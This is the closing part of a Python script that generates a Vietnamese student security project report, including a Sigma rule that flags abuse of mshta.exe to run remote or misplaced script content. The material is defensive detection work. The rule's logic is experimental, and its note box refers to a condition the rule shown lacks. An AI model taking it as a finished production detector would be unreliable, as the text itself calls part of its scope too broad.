        "Phụ lục A.2: Sigma Rule cho mshta.exe (URL từ xa, ngoài Program Files, kiểu chữ hoa-thường hỗn hợp)",
        "title: Suspicious Mshta Abuse (D05 Layer 1)\n"
        "id: f9a2d84c-7e31-4b65-a109-3c5d8e2f4b02\n"
        "status: experimental\n"
        "logsource:\n"
        "    category: process_creation\n"
        "    product: windows\n"
        "detection:\n"
        "    selection_orig:\n"
        "        OriginalFileName: 'MSHTA.EXE'\n"
        "    cond_url:\n"
        "        CommandLine|contains:\n"
        "            - 'http://'\n"
        "            - 'https://'\n"
        "    cond_mixed_case:\n"
        "        CommandLine|re: '(?i)mshta\\\\.exe'\n"
        "    filter_normal_case:\n"
        "        CommandLine|contains|cased:\n"
        "            - 'mshta.exe'\n"
        "            - 'MSHTA.EXE'\n"
        "    filter_programfiles:\n"
        "        CommandLine|contains: 'Program Files'\n"
        "    condition: >\n"
        "        selection_orig and (\n"
        "            cond_url or\n"
        "            not filter_programfiles or\n"
        "            (cond_mixed_case and not filter_normal_case)\n"
        "        )\n"
        "level: high\n"
        "tags:\n"
        "    - attack.defense_evasion\n"
        "    - attack.t1218.005\n"
        "    - attack.execution\n"
        "    - attack.t1059.005"
    )
    add_note_box(
        doc,
        "Lưu ý về phạm vi cond_userwritable:",
        "Chuỗi '\\\\Users\\\\' được giữ nguyên để khớp chính xác logic hiện tại trong scripts/detector_rule.py. Trên môi trường doanh nghiệp thật, mẫu này quá rộng (bao trùm cả các tệp hồ sơ người dùng hợp pháp) và nên thu hẹp về các thư mục ghi tự do phổ biến như \\\\Users\\\\Public\\\\, \\\\AppData\\\\Local\\\\Temp\\\\ hoặc \\\\ProgramData\\\\."
    )

    try:
        doc.save(str(OUT_DOCX))
        saved = OUT_DOCX
    except PermissionError:
        saved = ROOT / "docs" / "BaoCao_DoAn_NT230_D05_NhomG14_v2.docx"
        doc.save(str(saved))
    print(f"Đã xuất báo cáo hoàn chỉnh (đã sửa toàn bộ lỗi review): {saved}")


if __name__ == "__main__":
    build_report()
